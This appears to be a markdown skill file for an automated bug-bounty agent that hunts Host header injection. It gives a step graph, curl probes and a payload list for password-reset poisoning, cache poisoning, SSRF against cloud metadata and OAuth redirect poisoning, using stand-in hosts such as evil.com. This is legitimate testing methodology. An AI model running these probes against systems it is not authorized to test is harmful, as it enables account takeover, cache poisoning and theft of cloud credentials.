---
name: hunt-host-header
description: "Hunt Host Header Injection — password reset poisoning → ATO, web cache poisoning via unkeyed Host/X-Forwarded-Host, routing-based SSRF (Host picks upstream → cloud metadata/internal services), path-override SSRF/ACL-bypass (X-Original-URL/X-Rewrite-URL), OAuth redirect_uri/issuer poisoning, and absolute-URL link poisoning in emails. High to Critical when it reaches ATO or mass cache poisoning."
sources: portswigger_research, hackerone_public
report_count: 16
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "state-changing endpoints: password reset (/forgot-password), email verification, invite flows"
      
  - "cacheable HTML responses containing absolute URLs (script src, link, redirect, base)"
      
  - "OAuth/OIDC authorization endpoints"
      
  - "applications behind CDN/reverse proxy with Host-header routing"

requires:
  - "target serves HTML/HTTPS with host-derived URLs"
  - "access to test account for verification"
  - "ability to receive out-of-band callbacks (Collaborator)"

skip_if:
  - "target is API-only (no HTML responses)"
  - "all sensitive endpoints enforce strict Host allowlist"
  - "no reverse proxy or CDN in front of application"

related_skills:
  - hunt-password-reset: "complementary ATO via reset token theft"
  - hunt-cache-poisoning: "shared-cache variant of Host header reflection"
  - hunt-ssrf: "internal service reach via Host header routing"
  - hunt-oauth: "OAuth flow poisoning variant"

## GRAPH

### 0. PRECHECK
type: probe
action: "Verify target serves HTML and has relevant endpoints"
run: |
  curl -sI "https://$TARGET/" | grep -i "content-type.*text/html"
pass: "HTML endpoint found" → 1. INIT
fail: "API-only or non-HTML target" → 9. SKIP
note: "Skip early if target cannot be manipulated via Host header"

### 1. INIT
type: probe
action: "Identify target endpoints and header injection opportunities"
run: |
  curl -s "https://$TARGET/" | grep -iE "forgot-password|reset|verify|admin"
  curl -sI "https://$TARGET/" | grep -iE "cache-control|cf-cache"
pass: "candidate endpoints discovered" → 2. PASSWORD_RESET
fail: "no HTML endpoints found" → 8. NOT_VULNERABLE
note: "Prerequisite: target serves HTML with host-derived URLs"

### 2. PASSWORD_RESET
type: probe
action: "Test host header injection in password reset flow"
run: |
  curl -s -X POST "https://$TARGET/forgot-password" \
    -H "Host: evil.com" \
    -H "Content-Type: application/json" \
    -d '{"email":"testuser@$TARGET"}'
pass: "reset link points to attacker host" → 6. VALIDATE
fail: "reset link remains legitimate" → 3. CACHE_POISON
note: "Use Collaborator domain for OOB token capture"

### 3. CACHE_POISON
type: probe
action: "Test unkeyed Host/X-Forwarded-Host reflection in cacheable response"
run: |
  URL="https://$TARGET/?cb=$RANDOM"
  curl -s "$URL" -H "X-Forwarded-Host: evilcdn.example" >/dev/null
  curl -s "$URL" | grep -i "evilcdn.example"
pass: "reflection visible without header" → 6. VALIDATE
fail: "reflection absent or header is keyed" → 4. SSRF
note: "Confirm Vary header does not include X-Forwarded-Host"

### 4. SSRF
type: probe
action: "Test routing-based SSRF via Host header"
run: |
  curl -s "https://$TARGET/latest/meta-data/" -H "Host: 169.254.169.254"
pass: "internal metadata response received" → 6. VALIDATE
fail: "no internal response" → 5. OAUTH
note: "Path remains /latest/meta-data/ on request line"

### 5. OAUTH
type: probe
action: "Test OAuth redirect_uri poisoning via Host header"
run: |
  curl -s "https://$TARGET/oauth/authorize?response_type=code&client_id=app&redirect_uri=https://$TARGET/cb" \
    -H "Host: evil.com" | grep -iE "redirect|location"
pass: "redirect points to attacker host" → 6. VALIDATE
fail: "redirect unchanged" → 8. NOT_VULNERABLE
note: "Verify actual redirect URL contains attacker host"

### 6. VALIDATE
type: detect
action: "Confirm findings with out-of-band verification"
run: |
  # Capture token delivery to Collaborator for reset
  # Verify fresh egress IP request still sees payload for cache
  # Check internal response content for SSRF
pass: "all validations confirmed" → 7. WRITE_FINDING
fail: "validation failed" → 8. NOT_VULNERABLE
note: "Requires test account access and/or Collaborator callback"

### 7. WRITE_FINDING
type: report
severity: High
title: "Host Header Injection — {vector} on {endpoint}"
evidence:
  - "captured reset link or redirect pointing to attacker host"
  - "verification of reflection in clean request"
  - "out-of-band confirmation via Collaborator or test account"
note: "Severity: Critical for password reset ATO, High for cache/SSRF/OAuth"

### 8. NOT_VULNERABLE
type: report
severity: none
action: "Target not vulnerable to host header injection"

### 9. SKIP
type: report
severity: none
action: "Skipped - target does not serve HTML or relevant endpoints"

## PAYLOADS

- password reset: Host: evil.com
- cache poisoning: X-Forwarded-Host: evilcdn.example
- SSRF: Host: 169.254.169.254
- OAuth: Host: evil.com to poison redirect_uri

## VALIDATION

1. Does the injected Host header cause the application to generate a URL (password reset link, redirect, or response body) that points to an attacker-controlled domain, verified via out-of-band capture or direct inspection?

2. Is the malicious reflection cached and served to subsequent requests that omit the injected header, confirming shared-cache poisoning?

3. Does manipulating the Host header cause the request to be routed to an internal service (e.g., cloud metadata) or return an internal response, confirming SSRF?

## CHAINS

| Finding | Chain to | Impact |
|---|---|---|
| Password reset link points to attacker host | hunt-password-reset | Critical — ATO for any user |
| X-Forwarded-Host reflected in absolute URL + cached | hunt-cache-poisoning | High — mass cache poisoning |
| Host header routes to internal metadata | hunt-ssrf | Critical — cloud credentials |
| OAuth redirect points to attacker host | hunt-oauth | Critical — ATO via code theft |
| Path-override via X-Original-URL | hunt-path-override | High — ACL bypass |

## REFERENCES

- PortSwigger Research: "Practical Web Cache Poisoning" (2018)
- PortSwigger Research: "Cracking the lens" / routing-based SSRF
- James Kettle: "Practical Web Cache Poisoning" blog series
- HackerOne Public Reports: Host Header Injection cases
- Skelet/Detectify: "Practical HTTP Host header attacks" (canonical write-up)
